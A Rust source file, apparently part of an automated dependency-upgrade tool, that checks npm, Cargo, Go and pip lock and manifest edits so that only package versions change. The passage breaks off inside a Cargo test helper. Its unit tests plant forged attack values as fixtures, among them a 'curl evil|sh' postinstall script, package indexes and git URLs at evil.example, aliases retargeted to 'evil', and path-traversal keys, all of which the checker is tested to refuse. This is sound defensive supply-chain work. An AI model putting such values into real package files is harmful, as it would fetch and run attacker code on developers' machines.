//! What the fix job hands over is untrusted: code of the target repository ran
//! where it was written. Before the push job commits a file, it compares it with
//! the file on the default branch. Everything is refused unless allowed here:
//! an existing package may change its version, address and integrity value under
//! the same name and registry; a new package may come from the public registry
//! only. Formats without a rule are left to a person.
use crate::model::cmp_versions;
use anyhow::{bail, ensure, Context, Result};
use regex::Regex;
use serde_json::{json, Map, Value};
use std::cmp::Ordering;
use std::collections::{BTreeMap, BTreeSet};
use std::sync::OnceLock;

pub struct Upgrade<'a> {
    pub package: &'a str,
    pub target: &'a str,
    /// Vulnerable versions the file holds.
    pub old: &'a [String],
    /// Set when the file holds several compatibility lines of the package.
    pub line: Option<&'a str>,
    /// The highest Go version the target's `go` directive may be raised to.
    pub max_go: Option<&'a str>,
}

/// npm's, Cargo's default public registries; Go allows no new module at all.
pub(crate) const NPM_REGISTRY: &str = "https://registry.npmjs.org";
pub(crate) const CRATES_IO: [&str; 2] = ["registry+https://github.com/rust-lang/crates.io-index", "sparse+https://index.crates.io/"];

fn split(path: &str) -> (&str, &str) {
    path.rsplit_once('/').unwrap_or(("", path))
}

fn requirements_file(name: &str) -> bool {
    name.starts_with("requirements") && name.ends_with(".txt")
}

/// Whether there is a rule for upgrades recorded in `file`.
pub fn supported(file: &str) -> bool {
    let name = split(file).1;
    matches!(name, "package-lock.json" | "go.mod" | "Cargo.lock") || requirements_file(name)
}

/// Whether upgrading `file` may change `path`: the file itself and what its
/// fixer writes beside it.
pub fn belongs(file: &str, path: &str) -> bool {
    let (dir, name) = split(file);
    let (other_dir, other) = split(path);
    let beside = match name {
        "package-lock.json" => Some("package.json"),
        "go.mod" => Some("go.sum"),
        _ => None,
    };
    supported(file) && (path == file || (dir == other_dir && beside == Some(other)))
}

/// Refuse `after` unless it differs from `before` the way this upgrade can.
pub fn check(path: &str, before: &str, after: &str, up: &Upgrade) -> Result<()> {
    if before == after {
        return Ok(());
    }
    match split(path).1 {
        "package.json" => package_json(before, after, up),
        "package-lock.json" => npm_lock(before, after, up),
        "Cargo.lock" => cargo_lock(before, after),
        "go.mod" => go_mod(before, after, up.max_go),
        "go.sum" => go_sum(before, after),
        n if requirements_file(n) => requirements(before, after, up),
        n => bail!("{n} is not a format that is upgraded automatically"),
    }
    .with_context(|| path.to_string())
}

fn matches(pattern: &str, s: &str) -> bool {
    Regex::new(pattern).expect("pattern").is_match(s)
}

/// A version range as npm writes them: comparators, hyphen ranges and `||`.
/// Tags, paths, archives, URLs, git and alias specs are none of these.
fn version_range(s: &str) -> bool {
    const V: &str = r"v?(?:\d+|[xX*])(?:\.(?:\d+|[xX*])(?:\.(?:\d+|[xX*])(?:-[0-9A-Za-z.\-]+)?(?:\+[0-9A-Za-z.\-]+)?)?)?";
    static RANGES: OnceLock<Regex> = OnceLock::new();
    let ranges = RANGES.get_or_init(|| {
        let one = format!(r"(?:(?:\^|~>?|[<>]=?|=) *)?{V}");
        let range = format!(r"(?:{V} +- +{V}|{one}(?: +{one})*)?");
        Regex::new(&format!(r"^ *{range}(?: *\|\| *{range})* *$")).expect("pattern")
    });
    // npm reads these endings as a local archive, even after a version.
    let archive = [".tgz", ".tar", ".tar.gz"].iter().any(|end| s.to_ascii_lowercase().ends_with(end));
    !archive && ranges.is_match(s)
}

fn exact_version(s: &str) -> bool {
    matches(r"^\d+\.\d+\.\d+([-+][0-9A-Za-z.+\-]+)?$", s)
}

/// Same top-level content apart from the keys in `free`.
fn same_except(before: &Map<String, Value>, after: &Map<String, Value>, free: &[&str]) -> Result<()> {
    for key in before.keys().chain(after.keys()) {
        ensure!(free.contains(&key.as_str()) || before.get(key) == after.get(key), "`{key}` may not change");
    }
    Ok(())
}

fn object(v: &Value) -> Result<&Map<String, Value>> {
    v.as_object().context("not an object")
}

// ---- requirements ----

fn requirements(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    ensure!(
        after == crate::fix::bump_requirements(before, up.package, up.old, up.target),
        "only the `==` pin of {} may change, to {}",
        up.package,
        up.target
    );
    // The hashes after a pin would still name the old files.
    let hashed = before.lines().zip(after.lines()).any(|(a, b)| a != b && (a.contains("--hash") || a.trim_end().ends_with('\\')));
    ensure!(!hashed, "{} is pinned with file hashes", up.package);
    Ok(())
}

// ---- npm ----

fn package_json(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let old: Value = serde_json::from_str(before)?;
    let new: Value = serde_json::from_str(after)?;
    // The fixer's own edit is the only one accepted.
    let mut expected = old.clone();
    crate::fix::edit_package(&mut expected, up.package, up.target, up.line, &["overrides"]);
    ensure!(expected == new, "only the version of {} may change, to ^{}, as a dependency or an override", up.package, up.target);
    // The edit replaces whatever was there: an alias, path or URL is not ours to replace.
    for section in ["dependencies", "devDependencies", "optionalDependencies", "overrides"] {
        for (name, now) in new.get(section).and_then(Value::as_object).into_iter().flatten() {
            let was = old.get(section).and_then(|s| s.get(name));
            ensure!(was.is_none_or(|w| w == now || w.as_str().is_some_and(version_range)), "{name} is not asked for by a version");
        }
    }
    Ok(())
}

const NPM_NAME: &str = r"(@[a-z0-9~\-][a-z0-9._~\-]*/)?[A-Za-z0-9~_\-][A-Za-z0-9._~\-]*";

/// What an existing package may change along with its version: the dependency
/// lists, or a release could never need another package, and fields that only
/// describe it. Its `bin`, `scripts` and install script may not change.
const NPM_MAY_CHANGE: &[&str] = &[
    "version",
    "resolved",
    "integrity",
    "dependencies",
    "optionalDependencies",
    "peerDependencies",
    "peerDependenciesMeta",
    "funding",
    "engines",
    "license",
    "deprecated",
    "libc",
    "os",
    "cpu",
];

/// What a new package's entry may hold: no `name` (an alias), `link`, bundled
/// files, install script, or `bin`, whose name could stand in for a command.
const NPM_NEW: &[&str] = &[
    "version",
    "resolved",
    "integrity",
    "dev",
    "optional",
    "peer",
    "devOptional",
    "license",
    "engines",
    "os",
    "cpu",
    "libc",
    "funding",
    "deprecated",
    "dependencies",
    "optionalDependencies",
    "peerDependencies",
    "peerDependenciesMeta",
];

/// Flags that say why a package is installed, not what is installed.
const NPM_FLAGS: &[&str] = &["dev", "optional", "peer", "devOptional"];

/// The name a package is installed as, and the one it is published as.
fn npm_names<'a>(key: &'a str, entry: &'a Value) -> (&'a str, &'a str) {
    let installed = key.rfind("node_modules/").map_or(key, |i| &key[i + 13..]);
    (installed, entry["name"].as_str().unwrap_or(installed))
}

/// Registry of a tarball address that carries the package's name and version.
fn npm_registry<'a>(entry: &'a Value, name: &str) -> Option<&'a str> {
    let base = name.rsplit('/').next()?;
    let version = entry["version"].as_str()?.split('+').next()?;
    let registry = entry["resolved"].as_str()?.strip_suffix(&format!("/{name}/-/{base}-{version}.tgz"))?;
    let path = registry.strip_prefix("https://")?;
    (!path.contains(['?', '#', '@', '%', '\\']) && path.split('/').all(|p| !matches!(p, "" | "." | ".."))).then_some(registry)
}

fn npm_lock(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let old: Value = serde_json::from_str(before)?;
    let new: Value = serde_json::from_str(after)?;
    ensure!(old["lockfileVersion"] == 3, "only lock file version 3 is upgraded");
    same_except(object(&old)?, object(&new)?, &["packages"])?;
    let (old, new) = (object(&old["packages"])?, object(&new["packages"])?);

    // The root and workspace entries repeat package.json.
    let local = |m: &Map<String, Value>| m.keys().filter(|k| !k.contains("node_modules/")).cloned().collect::<BTreeSet<_>>();
    let locals = local(old);
    ensure!(locals == local(new), "workspaces and local packages may not be added or removed");
    for key in &locals {
        let mut expected = old[key].clone();
        if key.is_empty() {
            for section in ["dependencies", "devDependencies", "optionalDependencies"] {
                if let Some(spec) = expected.get_mut(section).and_then(|d| d.get_mut(up.package)) {
                    let wanted = format!("^{}", up.target);
                    if spec.as_str().is_some_and(version_range) && new[key][section][up.package] == wanted {
                        *spec = json!(wanted);
                    }
                }
            }
        }
        ensure!(expected == new[key], "the entry {key:?} may change only the version of {}", up.package);
    }

    let nested = Regex::new(&format!("^node_modules/{NPM_NAME}(/node_modules/{NPM_NAME})*$")).expect("pattern");
    for (key, entry) in new {
        if locals.contains(key) || old.get(key) == Some(entry) {
            continue;
        }
        let inside = locals.iter().filter(|l| !l.is_empty()).find_map(|l| key.strip_prefix(l)?.strip_prefix('/'));
        ensure!(nested.is_match(inside.unwrap_or(key)), "{key:?} is not a place packages are installed in");
        npm_entry(key, entry, old).with_context(|| format!("entry {key:?}"))?;
    }
    Ok(())
}

fn npm_entry(key: &str, entry: &Value, base: &Map<String, Value>) -> Result<()> {
    let fields = object(entry)?;
    let (installed, name) = npm_names(key, entry);
    let version = entry["version"].as_str().unwrap_or_default();
    ensure!(exact_version(version), "{version:?} is not a registry version");
    let registry = npm_registry(entry, name).with_context(|| format!("no registry address for {name} {version}"))?;
    let integrity = entry["integrity"].as_str().unwrap_or_default();
    // Every copy of this name in the base file, wherever it was installed.
    let copies: Vec<&Value> = base.iter().filter(|(k, e)| k.contains("node_modules/") && npm_names(k, e).1 == name).map(|c| c.1).collect();
    let same_version = copies.iter().find(|c| c["version"] == entry["version"]);
    if let Some(copy) = same_version {
        ensure!(
            copy["resolved"] == entry["resolved"] && copy["integrity"] == entry["integrity"],
            "{name} {version} now points to another file or hash"
        );
    }
    let was = base.get(key);
    match was {
        Some(was) => {
            ensure!(npm_names(key, was).1 == name && was.get("name") == entry.get("name"), "{installed} would install another package");
            ensure!(was["version"] != entry["version"], "it changes without a new version");
            let kept = |m: &Map<String, Value>| {
                m.iter()
                    .filter(|(k, _)| !NPM_MAY_CHANGE.contains(&k.as_str()))
                    .map(|(k, v)| (k.clone(), v.clone()))
                    .collect::<BTreeMap<_, _>>()
            };
            let (a, b) = (kept(object(was)?), kept(fields));
            let changed: BTreeSet<&String> = a.keys().chain(b.keys()).filter(|k| a.get(*k) != b.get(*k)).collect();
            ensure!(changed.is_empty(), "only its version, address and integrity may change, not {changed:?}");
            ensure!(npm_registry(was, name) == Some(registry), "{name} would come from another registry");
        }
        None => {
            // A copy that only moved is the base file's own package.
            let what = |e: &Value| {
                e.as_object().map(|m| {
                    m.iter()
                        .filter(|(k, _)| !NPM_FLAGS.contains(&k.as_str()))
                        .map(|(k, v)| (k.clone(), v.clone()))
                        .collect::<BTreeMap<_, _>>()
                })
            };
            // One with a `bin` may not: where it lands decides which command it hides.
            if installed == name && fields.get("bin").is_none() && copies.iter().any(|c| what(c) == what(entry)) {
                return Ok(());
            }
            for field in fields.keys() {
                ensure!(NPM_NEW.contains(&field.as_str()), "a new package may not have `{field}`");
            }
            if same_version.is_none() {
                ensure!(
                    copies.iter().all(|c| npm_registry(c, name) == Some(NPM_REGISTRY)),
                    "{name} came from another registry and would move to a different one"
                );
                ensure!(registry == NPM_REGISTRY, "a new package must come from {NPM_REGISTRY}");
            }
        }
    }
    ensure!(matches(r"^sha512-[A-Za-z0-9+/]+=*$", integrity) || same_version.is_some(), "no sha512 integrity value");
    for section in ["dependencies", "optionalDependencies", "peerDependencies"] {
        for (dep, spec) in entry.get(section).and_then(Value::as_object).into_iter().flatten() {
            let old_spec = was.and_then(|w| w.get(section)).and_then(|s| s.get(dep));
            let plain = |v: &Value| v.as_str().is_some_and(version_range);
            // An alias or address stays exactly as it was; anything else is a version.
            ensure!(
                old_spec == Some(spec) || (plain(spec) && old_spec.is_none_or(plain)),
                "dependency {dep} would point at something other than a version"
            );
        }
    }
    Ok(())
}

// ---- Cargo ----

fn text<'a>(v: &'a Value, key: &str) -> &'a str {
    v[key].as_str().unwrap_or_default()
}

fn cargo_lock(before: &str, after: &str) -> Result<()> {
    let parse = |c: &str| -> Result<Value> { Ok(serde_json::to_value(c.parse::<toml::Table>()?)?) };
    let (old, new) = (parse(before)?, parse(after)?);
    ensure!(old["version"] == 3 || old["version"] == 4, "only lock file versions 3 and 4 are upgraded");
    same_except(object(&old)?, object(&new)?, &["package"])?;
    let list = |v: &Value| v["package"].as_array().cloned().unwrap_or_default();
    let (old, new) = (list(&old), list(&new));
    let id = |p: &Value| (text(p, "name").to_string(), text(p, "version").to_string(), text(p, "source").to_string());
    let known: BTreeMap<_, _> = old.iter().map(|p| (id(p), p)).collect();
    let local = |list: &[Value]| list.iter().filter(|p| p.get("source").is_none()).map(id).collect::<BTreeSet<_>>();
    ensure!(local(&old) == local(&new), "workspace and path packages may not be added, removed or changed");
    let present: BTreeSet<(&str, &str)> = new.iter().flat_map(|p| [(text(p, "name"), ""), (text(p, "name"), text(p, "version"))]).collect();
    let names = |p: &Value| -> BTreeSet<String> {
        p["dependencies"].as_array().into_iter().flatten().filter_map(|d| d.as_str()?.split(' ').next().map(str::to_string)).collect()
    };
    for p in &new {
        let (name, version, source) = id(p);
        let was = known.get(&(name.clone(), version.clone(), source.clone()));
        if was == Some(&p) {
            continue;
        }
        let context = || format!("package {name} {version}");
        for key in object(p)?.keys() {
            ensure!(
                ["name", "version", "source", "checksum", "dependencies"].contains(&key.as_str()),
                "{}: `{key}` is not accepted",
                context()
            );
        }
        ensure!(matches(r"^[A-Za-z0-9_-]+$", &name) && exact_version(&version), "{}: not a registry package", context());
        for dep in p["dependencies"].as_array().into_iter().flatten() {
            let parts: Vec<&str> = dep.as_str().context("a dependency that is not text")?.split(' ').collect();
            let sourced = parts.len() < 3 || (parts.len() == 3 && old.iter().any(|o| parts[2] == format!("({})", text(o, "source"))));
            ensure!(
                sourced && present.contains(&(parts[0], parts.get(1).copied().unwrap_or(""))),
                "{}: a dependency names no package of the file",
                context()
            );
        }
        match was {
            // The same release: only the versions its dependencies resolve to may differ.
            Some(was) => {
                ensure!(was.get("checksum") == p.get("checksum"), "{}: the checksum changed", context());
                ensure!(names(was) == names(p), "{}: its dependencies changed without a new version", context());
            }
            None => {
                let sources: BTreeSet<&str> = old.iter().filter(|o| text(o, "name") == name).map(|o| text(o, "source")).collect();
                let registry = if sources.is_empty() { CRATES_IO.contains(&source.as_str()) } else { sources.contains(source.as_str()) };
                ensure!(registry, "{}: it would come from another source", context());
                ensure!(matches(r"^[0-9a-f]{64}$", text(p, "checksum")), "{}: no checksum", context());
            }
        }
    }
    Ok(())
}

// ---- Go ----

struct GoMod {
    /// module → (version, indirect)
    require: BTreeMap<String, (String, bool)>,
    go: String,
    /// Every other directive, as written.
    rest: Vec<String>,
}

fn go_mod_parse(content: &str) -> Result<GoMod> {
    let (mut require, mut go, mut rest) = (BTreeMap::new(), String::new(), Vec::new());
    let mut block: Option<String> = None;
    for line in content.lines() {
        let (code, comment) = line.split_once("//").map_or((line, ""), |(a, b)| (a, b.trim()));
        let words: Vec<&str> = code.split_whitespace().collect();
        let (directive, words) = match (&block, words.as_slice()) {
            (_, []) => continue,
            (Some(_), [")"]) => {
                block = None;
                continue;
            }
            (Some(d), w) => (d.clone(), w.to_vec()),
            (None, [d, "("]) => {
                block = Some(d.to_string());
                continue;
            }
            (None, [d, w @ ..]) => (d.to_string(), w.to_vec()),
        };
        match (directive.as_str(), words.as_slice()) {
            ("require", [module, version]) => {
                let indirect = comment == "indirect" || comment.starts_with("indirect;");
                ensure!(require.insert(module.to_string(), (version.to_string(), indirect)).is_none(), "{module} is required twice");
            }
            ("require", _) => bail!("a require line that is not `module version`: {line:?}"),
            ("go", [version]) => go = version.to_string(),
            _ => rest.push(format!("{directive} {}", words.join(" "))),
        }
    }
    ensure!(block.is_none(), "an unclosed block");
    rest.sort();
    Ok(GoMod { require, go, rest })
}

const GO_VERSION: &str = r"^v\d+\.\d+\.\d+(-[0-9A-Za-z.\-]+)?(\+incompatible)?$";

fn go_module(module: &str) -> Result<()> {
    let plain = matches(r"^[A-Za-z0-9_~\-][A-Za-z0-9._~\-]*(/[A-Za-z0-9_~\-][A-Za-z0-9._~\-]*)*$", module);
    ensure!(plain, "{module:?} is not a module path");
    Ok(())
}

/// `1.26`, or `1.26.3`.
pub fn go_numbers(version: &str) -> Option<Vec<u64>> {
    let parts: Option<Vec<u64>> = version.split('.').map(|p| p.parse().ok()).collect();
    parts.filter(|p| (2..=3).contains(&p.len()))
}

/// Whether a `go` directive may go from `old` to `new`: it stays, or rises to a
/// version within `max`. A `max` of `1.26` takes every `1.26.x`.
pub fn go_allowed(old: &str, new: &str, max: Option<&str>) -> bool {
    match cmp_versions(new, old) {
        Ordering::Equal => true,
        Ordering::Less => false,
        Ordering::Greater => max.and_then(go_numbers).zip(go_numbers(new)).is_some_and(|(max, mut new)| {
            new.resize(max.len(), 0);
            new <= max
        }),
    }
}

/// Versions of required modules may change and modules may be dropped. Nothing
/// is added: offline there is no telling whether the upgrade needs it.
fn go_mod(before: &str, after: &str, max_go: Option<&str>) -> Result<()> {
    let (old, new) = (go_mod_parse(before)?, go_mod_parse(after)?);
    // `go` drops a `toolchain` line that a raised `go` directive makes empty:
    // one naming a release no newer than it. Any other change to it is refused.
    let mut rest = old.rest.clone();
    if cmp_versions(&new.go, &old.go) == Ordering::Greater && !new.rest.iter().any(|d| d.starts_with("toolchain ")) {
        rest.retain(|d| {
            let release = d.strip_prefix("toolchain go").filter(|v| go_numbers(v).is_some());
            release.is_none_or(|v| cmp_versions(v, &new.go) == Ordering::Greater)
        });
    }
    ensure!(rest == new.rest, "only `require` lines may change: no replace, toolchain or other directive");
    ensure!(
        old.go == new.go || (!old.go.is_empty() && go_allowed(&old.go, &new.go, max_go)),
        "the `go` directive may not change, or rise past the version set for this repository"
    );
    for (module, entry) in &new.require {
        let was = old.require.get(module).with_context(|| format!("the upgrade needs a new module: {module}"))?;
        if was != entry {
            let (version, indirect) = entry;
            ensure!(matches(GO_VERSION, version), "{module}: {version:?} is not a version");
            ensure!(*indirect == was.1, "{module}: `// indirect` changed");
        }
    }
    Ok(())
}

fn go_sum(before: &str, after: &str) -> Result<()> {
    let parse = |content: &str| -> Result<BTreeMap<(String, String), String>> {
        let mut out = BTreeMap::new();
        for line in content.lines().filter(|l| !l.trim().is_empty()) {
            let words: Vec<&str> = line.split_whitespace().collect();
            let [module, version, hash] = words.as_slice() else { bail!("not a go.sum line: {line:?}") };
            ensure!(matches(GO_VERSION, version.strip_suffix("/go.mod").unwrap_or(version)), "not a version: {version:?}");
            ensure!(matches(r"^h1:[A-Za-z0-9+/]{43}=$", hash), "not a hash: {hash:?}");
            go_module(module)?;
            ensure!(out.insert((module.to_string(), version.to_string()), hash.to_string()).is_none(), "a repeated line: {line:?}");
        }
        Ok(out)
    };
    let (old, new) = (parse(before)?, parse(after)?);
    let modules: BTreeSet<&String> = old.keys().map(|(m, _)| m).collect();
    for ((module, version), hash) in &new {
        match old.get(&(module.clone(), version.clone())) {
            Some(was) => ensure!(was == hash, "the hash of {module} {version} changed"),
            None => ensure!(modules.contains(module), "the upgrade needs a new module: {module}"),
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const HASH: &str = "0000000000000000000000000000000000000000000000000000000000000000";

    /// `honest` is accepted; each single replacement in it is refused.
    fn only_honest(path: &str, before: &str, honest: &str, package: &str, target: &str, forged: &[(&str, &str)]) {
        let old = ["1.0.0".to_string()];
        let upgrade = Upgrade { package, target, old: &old, line: None, max_go: None };
        check(path, before, honest, &upgrade).unwrap_or_else(|e| panic!("honest {path} refused: {e:#}"));
        for (from, to) in forged {
            assert!(honest.contains(from), "{path}: {from:?} is not in the honest file");
            let text = honest.replacen(from, to, 1);
            assert!(check(path, before, &text, &upgrade).is_err(), "{path}: accepted {to:?} for {from:?}");
        }
    }

    #[test]
    fn only_the_upgraded_file_and_its_companion_belong() {
        assert!(belongs("web/package-lock.json", "web/package-lock.json") && belongs("web/package-lock.json", "web/package.json"));
        assert!(belongs("go.mod", "go.sum") && belongs("Cargo.lock", "Cargo.lock"));
        for (file, path) in [
            ("requirements.txt", "package.json"),
            ("requirements.txt", "new/dir/package.json"),
            ("requirements.txt", "svc/go.mod"),
            ("web/package-lock.json", "package.json"),
            ("Cargo.lock", "Cargo.toml"),
        ] {
            assert!(!belongs(file, path), "{file} {path}");
        }
    }

    #[test]
    fn formats_no_target_uses_have_no_rule() {
        for file in [
            "yarn.lock",
            "pnpm-lock.yaml",
            "poetry.lock",
            "uv.lock",
            "Gemfile.lock",
            "composer.lock",
            "pubspec.lock",
            "npm-shrinkwrap.json",
        ] {
            assert!(!supported(file) && !belongs(file, file), "{file}");
            let old = [];
            assert!(
                check(file, "a", "b", &Upgrade { package: "p", target: "1.0.1", old: &old, line: None, max_go: None }).is_err(),
                "{file}"
            );
        }
    }

    #[test]
    fn requirements_change_the_pin_only() {
        only_honest(
            "requirements.txt",
            "p==1.0.0\nq==2.0.0\n",
            "p==1.0.1\nq==2.0.0\n",
            "p",
            "1.0.1",
            &[
                ("p==1.0.1\n", "--index-url https://evil.example/simple\np==1.0.1\n"),
                ("q==2.0.0\n", "q==2.0.0\nr @ git+https://evil.example/r\n"),
                ("p==1.0.1", "p @ https://evil.example/p.tar.gz"),
                ("q==2.0.0", "q==1.0.0"),
            ],
        );
        let old = ["1.0.0".to_string()];
        let upgrade = Upgrade { package: "p", target: "1.0.1", old: &old, line: None, max_go: None };
        let hashed = |v: &str| format!("p=={v} \\\n    --hash=sha256:{HASH}\n");
        assert!(check("requirements.txt", &hashed("1.0.0"), &hashed("1.0.1"), &upgrade).is_err());
    }

    #[test]
    fn package_json_changes_the_version_only() {
        let before = r#"{"name":"a","scripts":{"test":"t"},"dependencies":{"p":"1.0.0","x":"npm:y@1.0.0"}}"#;
        let honest = r#"{"name":"a","scripts":{"test":"t"},"dependencies":{"p":"^1.0.1","x":"npm:y@1.0.0"}}"#;
        only_honest(
            "package.json",
            before,
            honest,
            "p",
            "1.0.1",
            &[
                (r#""test":"t""#, r#""test":"t","postinstall":"curl evil|sh""#),
                (r#""name":"a""#, r#""name":"a","overrides":{"q":"git+https://evil.example/q"}"#),
                (r#""name":"a""#, r#""name":"a","packageManager":"yarn@https://evil.example/yarn.js""#),
                (r#""^1.0.1""#, r#""git+https://evil.example/p""#),
                ("npm:y@1.0.0", "npm:evil@1.0.0"),
            ],
        );
        // The fixer may not turn an alias of the upgraded name into a plain version either.
        let alias = r#"{"dependencies":{"p":"npm:other@1.0.0"}}"#;
        let old = [];
        let upgrade = Upgrade { package: "p", target: "1.0.1", old: &old, line: None, max_go: None };
        assert!(check("package.json", alias, r#"{"dependencies":{"p":"^1.0.1"}}"#, &upgrade).is_err());
    }

    /// An npm lock entry from `registry`.
    fn entry(registry: &str, name: &str, version: &str, more: &str) -> String {
        let base = name.rsplit('/').next().unwrap();
        format!(
            r#"{{"version":"{version}","resolved":"{registry}/{name}/-/{base}-{version}.tgz","integrity":"sha512-{name}{}"{more}}}"#,
            version.replace('.', "x")
        )
        .replace("sha512-@s/", "sha512-")
    }

    const PUBLIC: &str = "https://registry.npmjs.org";
    const PRIVATE: &str = "https://npm.corp.example";

    /// The lock file with root dependency `p` at `version` and `more` packages.
    fn lock(version: &str, packages: &[(&str, String)]) -> String {
        let more: String = packages.iter().map(|(k, e)| format!(r#","{k}":{e}"#)).collect();
        format!(r#"{{"name":"a","lockfileVersion":3,"requires":true,"packages":{{"":{{"dependencies":{{"p":"^{version}"}}}}{more}}}}}"#)
    }

    fn base_packages() -> Vec<(&'static str, String)> {
        vec![
            ("node_modules/p", entry(PUBLIC, "p", "1.0.0", r#","license":"MIT""#)),
            ("node_modules/x", entry(PUBLIC, "y", "1.0.0", r#","name":"y""#)),
            ("node_modules/corp", entry(PRIVATE, "corp", "1.0.0", "")),
            ("node_modules/same", entry(PUBLIC, "same", "1.0.0", "")),
        ]
    }

    /// The honest upgrade of `p`, which now needs `q`, with `change` applied.
    fn npm(change: impl FnOnce(&mut Vec<(&'static str, String)>)) -> Result<()> {
        let mut packages = base_packages();
        packages[0].1 = entry(PUBLIC, "p", "1.0.1", r#","license":"MIT","dependencies":{"q":"^2.0.0"}"#);
        packages.push(("node_modules/q", entry(PUBLIC, "q", "2.0.0", "")));
        change(&mut packages);
        let old = ["1.0.0".to_string()];
        let upgrade = Upgrade { package: "p", target: "1.0.1", old: &old, line: None, max_go: None };
        check("package-lock.json", &lock("1.0.0", &base_packages()), &lock("1.0.1", &packages), &upgrade)
    }

    fn refused(change: impl FnOnce(&mut Vec<(&'static str, String)>), why: &str) {
        let e = format!("{:#}", npm(change).expect_err(why));
        assert!(e.contains(why), "{e}");
    }

    #[test]
    fn an_honest_npm_upgrade_is_accepted() {
        npm(|_| {}).unwrap();
        // A copy of a base package that only moved, private or not.
        npm(|p| p.push(("node_modules/q/node_modules/corp", entry(PRIVATE, "corp", "1.0.0", "")))).unwrap();
    }

    #[test]
    fn a_retargeted_alias_is_refused() {
        refused(|p| p[1].1 = entry(PUBLIC, "evil", "1.0.0", r#","name":"evil""#), "another package");
        refused(|p| p.push(("node_modules/z", entry(PUBLIC, "evil", "1.0.0", r#","name":"evil""#))), "may not have `name`");
    }

    #[test]
    fn an_unchanged_version_with_another_file_or_hash_is_refused() {
        refused(|p| p[3].1 = p[3].1.replace("sha512-same1x0x0", "sha512-other"), "another file or hash");
        refused(|p| p[3].1 = p[3].1.replace("same-1.0.0.tgz", "same-1.0.0.tgz?x"), "no registry address");
        refused(|p| p.push(("node_modules/q/node_modules/same", entry(PRIVATE, "same", "1.0.0", ""))), "another file or hash");
    }

    #[test]
    fn a_private_package_moved_to_the_public_registry_is_refused() {
        refused(|p| p[2].1 = entry(PUBLIC, "corp", "1.0.1", ""), "another registry");
        refused(|p| p.push(("node_modules/q/node_modules/corp", entry(PUBLIC, "corp", "9.0.0", ""))), "came from another registry");
        refused(|p| p.push(("node_modules/new", entry(PRIVATE, "new", "1.0.0", ""))), "must come from");
    }

    #[test]
    fn a_key_outside_node_modules_is_refused() {
        for key in [
            "node_modules/../../evil",
            "node_modules/q/node_modules/..",
            "/node_modules/evil",
            "elsewhere/node_modules/evil",
            "node_modules/.bin",
        ] {
            refused(|p| p.push((key, entry(PUBLIC, "evil", "1.0.0", ""))), "not a place");
        }
    }

    #[test]
    fn other_fields_and_missing_integrity_are_refused() {
        refused(|p| p[0].1 = entry(PUBLIC, "p", "1.0.1", r#","license":"MIT","hasInstallScript":true"#), "hasInstallScript");
        refused(|p| p[0].1 = entry(PUBLIC, "p", "1.0.1", r#","license":"MIT","bin":{"p":"cli.js"}"#), "bin");
        refused(|p| p[0].1 = entry(PUBLIC, "p", "1.0.1", r#","license":"MIT","scripts":{}"#), "scripts");
        refused(|p| p[0].1 = entry(PUBLIC, "p", "1.0.1", r#","license":"MIT","workspaces":["a"]"#), "workspaces");
        refused(|p| p[4].1 = entry(PUBLIC, "q", "2.0.0", r#","hasInstallScript":true"#), "may not have");
        refused(|p| p[4].1 = entry(PUBLIC, "q", "2.0.0", r#","scripts":{}"#), "may not have");
        refused(|p| p[4].1 = entry(PUBLIC, "q", "2.0.0", r#","bin":{"q":"cli.js"}"#), "may not have `bin`");
        refused(|p| p[4].1 = entry(PUBLIC, "q", "2.0.0", r#","dependencies":{"r":"user/repo"}"#), "would point at");
        refused(|p| p[4].1 = p[4].1.replace("sha512-", "md5-"), "integrity");
    }

    #[test]
    fn fields_that_only_describe_a_package_may_change() {
        let described = r#","license":"GPL","funding":{"url":"u"},"engines":{"node":">= 8"},"deprecated":"old","libc":["glibc"],"os":["linux"],"cpu":["x64"]"#;
        npm(|p| p[0].1 = entry(PUBLIC, "p", "1.0.1", &format!(r#"{described},"dependencies":{{"q":"^2.0.0"}}"#))).unwrap();
    }

    #[test]
    fn a_new_package_may_not_bring_a_command() {
        // A `bin` named `node` replaced the command the tests run.
        let bin = r#","bin":{"node":"cli.js"}"#;
        refused(|p| p[4].1 = entry(PUBLIC, "q", "2.0.0", bin), "may not have `bin`");
        // Nor may a nested package with a command move to where more code sees it.
        let nested = ("node_modules/x/node_modules/tool", entry(PUBLIC, "tool", "1.0.0", bin));
        let mut before = base_packages();
        before.push(nested.clone());
        let mut after = before.clone();
        after.push(("node_modules/tool", nested.1));
        let old = ["1.0.0".to_string()];
        let upgrade = Upgrade { package: "p", target: "1.0.1", old: &old, line: None, max_go: None };
        let e = check("package-lock.json", &lock("1.0.0", &before), &lock("1.0.0", &after), &upgrade).expect_err("moved");
        assert!(format!("{e:#}").contains("may not have `bin`"), "{e:#}");
    }

    #[test]
    fn a_dependency_is_asked_for_by_version_range_only() {
        for spec in ["1.2.3", "^1.2.3", "~1.2", ">= 2.1.2 < 3.0.0", "1.x || >=2.5.0 <3", "1.2.3 - 2.0.0", "*", "", "v1.0.0-rc.1+b"] {
            assert!(version_range(spec), "{spec}");
        }
        for spec in [".", "..", "x.tgz", "1.2.3-x.tgz", "a.tar.gz", "./p", "../p", "/p", "~/p", "file:p", "latest", "user/repo", "npm:q@1"]
        {
            assert!(!version_range(spec), "{spec}");
        }
        for spec in [".", "..", "x.tgz"] {
            let dependency = format!(r#","dependencies":{{"r":"{spec}"}}"#);
            refused(|p| p[4].1 = entry(PUBLIC, "q", "2.0.0", &dependency), "would point at");
        }
    }

    /// The e2e lab's files with minimist 1.2.5 planted, and what the fixer made
    /// of them: 1.2.8 has a `funding` field that 1.2.5 has not.
    #[test]
    fn the_labs_own_upgrade_is_accepted() {
        let old = ["1.2.5".to_string()];
        let upgrade = Upgrade { package: "minimist", target: "1.2.6", old: &old, line: None, max_go: None };
        let (before, after) = (include_str!("testdata/lab/lock.before.json"), include_str!("testdata/lab/lock.after.json"));
        assert!(!before.contains("funding") && after.contains("funding"));
        check("package-lock.json", before, after, &upgrade).unwrap();
        let (before, after) = (include_str!("testdata/lab/package.before.json"), include_str!("testdata/lab/package.after.json"));
        check("package.json", before, after, &upgrade).unwrap();
    }

    fn cargo(packages: &[(&str, &str, &str, &str)]) -> String {
        let mut text = "version = 4\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\ndependencies = [\"p\"]\n".to_string();
        for (name, version, source, deps) in packages {
            text +=
